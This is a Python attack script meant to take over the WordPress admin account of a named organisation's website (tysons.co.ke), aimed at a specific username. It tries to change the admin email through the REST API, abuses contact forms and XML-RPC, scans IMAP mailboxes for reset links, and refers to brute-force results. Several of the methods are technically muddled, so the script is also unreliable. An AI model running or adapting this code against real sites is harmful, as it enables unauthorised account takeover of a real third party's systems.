#!/usr/bin/env python3
"""
Tysons Limited - Password Reset Email Interception
Multiple methods to intercept or exploit password reset
"""

import requests
import re
import time
import base64
import smtplib
import imaplib
import email
from email.parser import BytesParser
from email.policy import default
from urllib.parse import urljoin, parse_qs, urlparse
import socket
import threading
from http.server import HTTPServer, BaseHTTPRequestHandler

class PasswordResetInterceptor:
    def __init__(self, target, username="esanya"):
        self.target = target
        self.username = username
        self.session = requests.Session()
        self.reset_links = []
        
    # --------------------------------------------------------------------
    # METHOD 1: SMTP/IMAP Email Interception
    # --------------------------------------------------------------------
    
    def intercept_smtp(self, smtp_server, smtp_port=25, smtp_user=None, smtp_pass=None):
        """Intercept SMTP traffic to capture reset emails"""
        print(f"[*] Attempting SMTP interception on {smtp_server}:{smtp_port}")
        
        try:
            # Connect to SMTP
            smtp = smtplib.SMTP(smtp_server, smtp_port)
            smtp.ehlo()
            
            if smtp_user and smtp_pass:
                smtp.login(smtp_user, smtp_pass)
            
            # We can't directly read emails via SMTP, need IMAP for that
            print("[!] SMTP connection established, but need IMAP to read emails")
            smtp.quit()
            return False
            
        except Exception as e:
            print(f"[-] SMTP interception failed: {e}")
            return False
    
    def intercept_imap(self, imap_server, imap_port=993, username=None, password=None):
        """Intercept IMAP to read reset emails"""
        print(f"[*] Attempting IMAP interception on {imap_server}:{imap_port}")
        
        try:
            # Connect to IMAP
            imap = imaplib.IMAP4_SSL(imap_server, imap_port)
            imap.login(username, password)
            imap.select('INBOX')
            
            # Search for reset emails
            result, data = imap.search(None, 'SUBJECT "Password Reset"')
            
            if result == 'OK':
                for num in data[0].split():
                    result, msg_data = imap.fetch(num, '(RFC822)')
                    if result == 'OK':
                        msg = BytesParser(policy=default).parsebytes(msg_data[0][1])
                        
                        # Extract reset link
                        reset_link = self.extract_reset_link_from_email(msg)
                        if reset_link:
                            print(f"[!] Password reset link found: {reset_link}")
                            self.reset_links.append(reset_link)
            
            imap.close()
            imap.logout()
            return True
            
        except Exception as e:
            print(f"[-] IMAP interception failed: {e}")
            return False
    
    def extract_reset_link_from_email(self, msg):
        """Extract password reset link from email"""
        # Check all parts of email
        for part in msg.walk():
            if part.get_content_type() in ['text/plain', 'text/html']:
                content = part.get_content()
                
                # Look for reset links
                patterns = [
                    r'(https?://[^\s]+wp-login\.php\?action=rp[^\s"\']+)',
                    r'(https?://[^\s]+wp-login\.php\?checkemail=[^\s"\']+)',
                    r'(https?://[^\s]+wp-admin/[^\s"\']+key=[^\s"\']+)',
                    r'(https?://[^\s]+wp-login\.php\?[^\s"\']+key=[^\s"\']+)',
                ]
                
                for pattern in patterns:
                    match = re.search(pattern, content)
                    if match:
                        return match.group(1)
        
        return None
    
    # --------------------------------------------------------------------
    # METHOD 2: Contact Form 7 Email Injection
    # --------------------------------------------------------------------
    
    def exploit_contact_form(self):
        """Use Contact Form 7 to send email to ourselves"""
        print("[*] Attempting Contact Form 7 email injection...")
        
        # Get contact form IDs
        try:
            response = self.session.get(f"{self.target}/wp-json/contact-form-7/v1/contact-forms")
            if response.status_code == 200:
                forms = response.json()
                
                for form in forms:
                    form_id = form.get('id')
                    form_title = form.get('title')
                    
                    print(f"[*] Found form: {form_title} (ID: {form_id})")
                    
                    # Try to submit form with our email
                    data = {
                        '_wpcf7': form_id,
                        '_wpcf7_version': '6.0.6',
                        '_wpcf7_unit_tag': f'wpcf7-f{form_id}-p1-o1',
                        'your-name': 'Admin',
                        'your-email': 'YOUR_EMAIL@example.com',  # Change to your email
                        'your-message': 'Password reset request',
                        'wpcf7_captcha': '1234'  # Try to bypass captcha
                    }
                    
                    response = self.session.post(
                        f"{self.target}/wp-json/contact-form-7/v1/contact-forms/{form_id}/feedback",
                        data=data
                    )
                    
                    if response.status_code == 200:
                        print(f"[+] Email injection to form {form_id}")
                        return True
        except Exception as e:
            print(f"[-] Contact form exploit failed: {e}")
        
        return False
    
    # --------------------------------------------------------------------
    # METHOD 3: WordPress REST API Email Change
    # --------------------------------------------------------------------
    
    def exploit_rest_api_email_change(self, auth=None):
        """Change admin email via REST API to intercept reset"""
        print("[*] Attempting email change via REST API...")
        
        headers = {}
        if auth:
            headers['Authorization'] = f'Basic {base64.b64encode(auth.encode()).decode()}'
        
        # Try to change admin email
        data = {
            'email': 'YOUR_EMAIL@example.com'  # Change to your email
        }
        
        try:
            response = self.session.post(
                f"{self.target}/wp-json/wp/v2/users/1",
                json=data,
                headers=headers
            )
            
            if response.status_code in [200, 201]:
                print("[+] Admin email changed!")
                print("[!] Password reset will now go to your email")
                return True
            else:
                print(f"[-] Email change failed: {response.status_code}")
                return False
                
        except Exception as e:
            print(f"[-] Email change error: {e}")
            return False
    
    # --------------------------------------------------------------------
    # METHOD 4: XML-RPC Email Injection
    # --------------------------------------------------------------------
    
    def exploit_xmlrpc_email(self):
        """Use XML-RPC to trigger password reset email"""
        print("[*] Attempting XML-RPC password reset...")
        
        payload = f'''<?xml version="1.0"?>
        <methodCall>
            <methodName>wp.getUsersBlogs</methodName>
            <params>
                <param>
                    <value>
                        <string>{self.username}</string>
                    </value>
                </param>
                <param>
                    <value>
                        <string>fake_password</string>
                    </value>
                </param>
            </params>
        </methodCall>'''
        
        try:
            response = self.session.post(
                f"{self.target}/xmlrpc.php",
                data=payload,
                headers={'Content-Type': 'text/xml'}
            )
            
            if response.status_code == 200:
                # Check if we got a login error (might trigger reset)
                if 'Incorrect password' in response.text:
                    print("[+] XML-RPC may have triggered password reset")
                    return True
                    
        except Exception as e:
            print(f"[-] XML-RPC exploit failed: {e}")
        
        return False
    
    # --------------------------------------------------------------------
    # METHOD 5: Local Email Server (for testing)
    # --------------------------------------------------------------------
    
    def start_local_email_server(self):
        """Start a local email server to catch reset emails"""
        class EmailHandler(BaseHTTPRequestHandler):
            def do_POST(self):
                content_length = int(self.headers.get('Content-Length', 0))
                post_data = self.rfile.read(content_length)
                print(f"[!] Received email: {post_data[:200]}")
                
                # Extract reset link
                reset_match = re.search(r'https?://[^\s]+wp-login\.php\?[^\s"\'<>]+', post_data.decode())
                if reset_match:
                    print(f"[!] RESET LINK FOUND: {reset_match.group(0)}")
                
                self.send_response(200)
                self.end_headers()
        
        try:
            server = HTTPServer(('0.0.0.0', 25), EmailHandler)
            print("[*] Local email server started on port 25")
            print("[*] Waiting for reset emails...")
            
            # Run in background thread
            thread = threading.Thread(target=server.serve_forever)
            thread.daemon = True
            thread.start()
            return server
            
        except Exception as e:
            print(f"[-] Failed to start email server: {e}")
            return None
    
    # --------------------------------------------------------------------
    # MAIN EXECUTION
    # --------------------------------------------------------------------
    
    def run_auto_intercept(self):
        """Automatically try all interception methods"""
        print("="*70)
        print("🎯 Tysons Limited - Password Reset Interception")
        print("="*70)
        print(f"Target: {self.target}")
        print(f"Username: {self.username}")
        print("="*70)
        
        # Method 1: Try REST API email change (if we have creds)
        print("\n[+] Method 1: REST API Email Change")
        if self.exploit_rest_api_email_change():
            print("[!] Email changed! Check your email for reset link")
        
        # Method 2: Contact Form injection
        print("\n[+] Method 2: Contact Form 7 Injection")
        if self.exploit_contact_form():
            print("[!] Form submission sent! Check your email")
        
        # Method 3: XML-RPC
        print("\n[+] Method 3: XML-RPC Trigger")
        self.exploit_xmlrpc_email()
        
        # Method 4: Start local email server (if port 25 is available)
        print("\n[+] Method 4: Local Email Server")
        # Uncomment below if you have permission to run email server
        # server = self.start_local_email_server()
        
        print("\n" + "="*70)
        print("[*] Interception attempts complete")
        print("[*] Check your email for reset links")
        print("[*] Monitor: bruteforce_results.txt for found passwords")
        print("="*70)

# ========================================================================
# MAIN
# ========================================================================

if __name__ == "__main__":
    interceptor = PasswordResetInterceptor("https://www.tysons.co.ke/properties", "esanya")
    interceptor.run_auto_intercept()
